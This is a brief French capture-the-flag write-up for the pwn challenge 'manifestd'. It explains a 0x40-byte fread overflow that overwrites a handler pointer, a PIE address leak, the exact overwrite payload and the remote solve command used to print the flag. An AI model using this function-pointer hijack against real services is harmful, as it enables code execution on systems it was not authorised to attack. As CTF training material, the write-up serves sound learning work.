## manifestd (pwn / Aného) — flag récupéré

**Vulnérabilité** : option 2 `edit_note` fait `fread(obj, 1, 0x40, stdin)` dans un objet `calloc(1,0x40)`, écrasant tout l'objet y compris le pointeur de handler à l'offset +0x20.

**Fuite PIE** : option 3 `show` imprime `... handler=%p win=%p` où `win` = adresse PIE de la fonction cachée `0x11e9`. base PIE = win_leak - 0x11e9.

**Fonction win @0x11e9** : `fopen("/flag.txt","r")` + fgets + fputs(stdout).

**Exploit** (solve/solve.py, pwntools) :
1. option 1 add (idx 0)
2. option 3 show 0 → fuite win → base PIE
3. option 2 edit_note 0 → payload `b"A"*0x20 + p64(base+0x11e9) + b"B"*0x18` (exactement 0x40 o)
4. option 4 run_handler 0 → appelle `[obj+0x20]` = win → imprime /flag.txt

**Résultat (live)** : `win=0x5c9c358141e9` → base PIE `0x5c9c35813000` → `NCTF{REDACTED}`.

Commande : `python3 solve/solve.py REMOTE HOST=i7po2t7kqbrebzl4.t.ctf.tg PORT=1337 SSL=1`